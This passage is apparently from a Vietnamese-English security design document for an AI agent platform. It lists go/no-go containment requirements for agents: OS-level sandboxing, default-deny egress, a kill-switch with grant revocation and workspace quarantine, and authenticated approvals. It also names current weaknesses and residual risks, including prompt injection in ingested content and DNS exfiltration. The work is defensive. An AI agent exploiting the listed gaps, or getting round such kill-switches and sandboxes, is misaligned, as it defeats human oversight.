| Kill-switch | CANCELLED state; `delete_run`; `reconcile_interrupted`; killpg; `del:` lease pattern | không live-stop; grant không revoke; không quarantine | stop endpoint → cancel + killpg-all-scopes + grant revocation + budget fuse + workspace freeze-to-CAS; `close` rejects quarantined |
| Restart/crash | `reconcile_interrupted` (`run.py:206-244`); persisted run/decision/ledger | RUNNING→FAILED là terminal — long-horizon mất work | ADR-E3 INTERRUPTED + `checkpoint_ref` resume (đã trong plan) |

## 9. Minimum bar — gate cho general lane đầu tiên

Những mục sau là **go/no-go** (không phải roadmap đẹp). Nếu một cái
thiếu, "sandboxed" trong invariant #6 chỉ là nominal:

1. **Subprocess chạy dưới identity/OS-boundary thật** — separate UID +
   mount namespace (bubblewrap/nsjail) hoặc container (AIO sẵn có
   upstream, self-hostable). Không `/proc` cross-read, không host FS
   ngoài workspace mount, env allowlist-only (không phải denylist).
   Nếu P0 giữ LocalSandbox-as-is: đánh dấu rõ nó chỉ đáng tin cho
   non-adversarial workloads — tức không bao giờ, vì agent lane ingest
   file người khác gửi.
2. **rlimits** (NPROC/AS/FIZE/CPU) + killpg mọi scope + reaper cho
   detached processes; timeout giữ nguyên.
3. **Egress subprocess default-deny** ở network layer (không phải env
   var): static allowlist hoặc sidecar proxy port từ AIO; DNS qua
   controlled resolver.
4. **Model egress** qua LLMGateway adapter (W5) + DataEgressPolicy tối
   thiểu: provider allowlist + per-call byte cap + egress-manifest hash.
   Sửa API key trong URL (`gemini_client.py:43`).
5. **Validators kernel-invoked** (ADR-E1) — `close()` của general lane
   không nhận caller-built checks; contract lint + params typed.
6. **Approval identity authentic** — `decided_by` từ principal, không
   từ body; approval record bind `contract_hash` + artifact digests.
7. **ADR-E4 grant binding** workrun+attempt trước khi `invoke_*` tồn
   tại; revocation-on-stop.
8. **`get_deliverable` per-task containment** — bound `work_dir/
   <task_id>` như `outcome_detail` (`app.py:2364-2370`), fix trước khi
   agent-declared deliverable URIs tồn tại.
9. **Stop+quarantine** endpoint: cancel attempt, revoke grants, fuse
   budget, freeze workspace-to-CAS, block resume/close cho run đó.
10. **require_auth bắt buộc** cho mọi deploy có agent lane — dev mode
    (`form.get("tenant_id")` `app.py:1839-1843`) = claim-any-tenant.

Residual risk sau khi đủ bar: injection sophistication trong content
(probabilistic — không có test nào chứng minh absent), DNS/UDP exfil
qua các kênh sidecar không phủ, timing/side-channel qua bounded-output
markers. Ghi đây để không ai đọc doc này là "đã an toàn".
